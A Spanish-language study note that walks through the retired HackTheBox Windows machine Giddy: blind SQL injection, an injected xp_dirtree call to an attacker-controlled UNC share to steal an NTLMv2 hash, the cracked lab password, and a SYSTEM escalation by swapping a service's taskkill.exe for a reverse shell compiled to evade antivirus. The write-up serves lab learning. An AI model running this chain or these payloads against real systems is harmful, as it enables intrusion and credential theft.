---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Giddy"
formato: máquina
leido: 
aliases:
  - HTB Giddy
  - Giddy
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-giddy

## De qué va

Máquina **Giddy** de HackTheBox (Windows, Media, retirada). Cadena **web → SYSTEM**: una **SQLi** en una app ASP.NET sirve para robar el hash de la cuenta SQL vía **`xp_dirtree`**; la shell que consigo está en **ConstrainedLanguage/AppLocker**, y el privesc es un **secuestro de binario** en un servicio (UniFi Video) con directorio escribible.

## Cadena en una línea

`masscan`/`nmap` (IIS 80/443, RDP, WinRM) → `/mvc` con **SQLi** en `ProductSubCategoryId` → **`xp_dirtree`** a una UNC mía → captura NTLMv2 de `Stacy` → `john` (`xNnWo6272k7x`) → **PowerShell Web Access** (`/remote`) en **ConstrainedLanguage** → enum por el **registro** encontra *Ubiquiti UniFi Video* → LPE (Exploit-DB 43390): el servicio corre como SYSTEM y ejecuta `taskkill.exe` desde `C:\ProgramData\unifi-video\` (**escribible**) → reemplazo `taskkill.exe` por un payload (compilado con mingw para evadir AV) → `Stop-Service` → shell SYSTEM.

## Reconocimiento y SQLi

> **Técnica:** [[MOC - Reconocimiento web]] · [[MOC - SQL injection]] · [[SQLi contextos - matriz de referencia]]
>
> 1. `nmap -sCV` → 80/443 (**IIS 10.0**), 3389 (RDP), 5985 (WinRM). `gobuster` → `/remote` (**PowerShell Web Access**) y `/mvc` (app custom).
> 2. En `/mvc` una `'` rompe la query. La inyección entra **sin romper la sentencia** (`...ProductSubCategoryId=19 order by 1` → 25 columnas, ninguna visible → ciega).

^sqli

## Foothold — xp_dirtree → crack → PS Web Access

> **Técnica:** [[MSSQL - matriz de referencia]] · [[Envenenamiento de resolución de nombres]] · [[Cracking offline - matriz de referencia]]
>
> 1. Aun sin ser `sa`, la SQLi permite llamar **`xp_dirtree`** a una UNC mía → `impacket-smbserver`/Responder captura el NTLMv2 de `Stacy`:
>    ```sql
>    ...ProductSubCategoryId=19 EXEC xp_dirtree '\\10.10.14.x\share'
>    ```
> 2. `john` → `Stacy:xNnWo6272k7x`.
> 3. **Confirma:** login en **PowerShell Web Access** (`/remote`) como `.\Stacy`. `$host.runspace.languagemode` → **`ConstrainedLanguage`** (AppLocker activo: nada de WMI, .NET ni scripts complejos).

^foothold

## Root — secuestro de binario en UniFi Video

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[Secuestro de binario por ruta escribible]]
>
> 1. Con AppLocker bloqueando lo normal, enumero software por el **registro** (`REG QUERY HKLM\...\Uninstall`) → *Ubiquiti UniFi Video*.
> 2. `searchsploit unifi video` → LPE 43390: el servicio corre como **SYSTEM** y al arrancar/parar ejecuta `C:\ProgramData\unifi-video\taskkill.exe`, en un directorio **escribible** (`icacls` lo confirma) y con permiso para parar/arrancar el servicio.
> 3. Dejo mi payload como `taskkill.exe`. `msfvenom` directo lo detecta el AV, así que compilo una reverse shell en C++ con **mingw** (`i686-w64-mingw32-g++`). `Stop-Service "Ubiquiti UniFi Video"` dispara la ejecución.
> 4. **Confirma:** reverse shell como `NT AUTHORITY\SYSTEM`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - SQL injection]] · [[MSSQL - matriz de referencia]] (`xp_dirtree`) · [[Cracking offline - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-giddy`)
- [ ] Candidato a zettel: **secuestro de binario por ruta escribible** — servicio privilegiado que ejecuta un binario desde un directorio con escritura para usuarios; reemplazarlo = ejecución como el servicio. Recurre (patrón de *unquoted path*, DLL hijack, etc.).
- [ ] Candidato a zettel/nota: **enumeración bajo ConstrainedLanguage/AppLocker** — consultar el registro cuando los cmdlets están bloqueados.

## Notas

Dos lecciones: `xp_dirtree` convierte una **SQLi ciega sin salida visible** en robo de hash (no necesito exfiltrar datos, sólo forzar la autenticación), y **AppLocker/ConstrainedLanguage se enumeran por el registro** cuando los caminos normales están cortados. El privesc es el clásico de **directorio escribible + servicio que ejecuta algo desde ahí**.
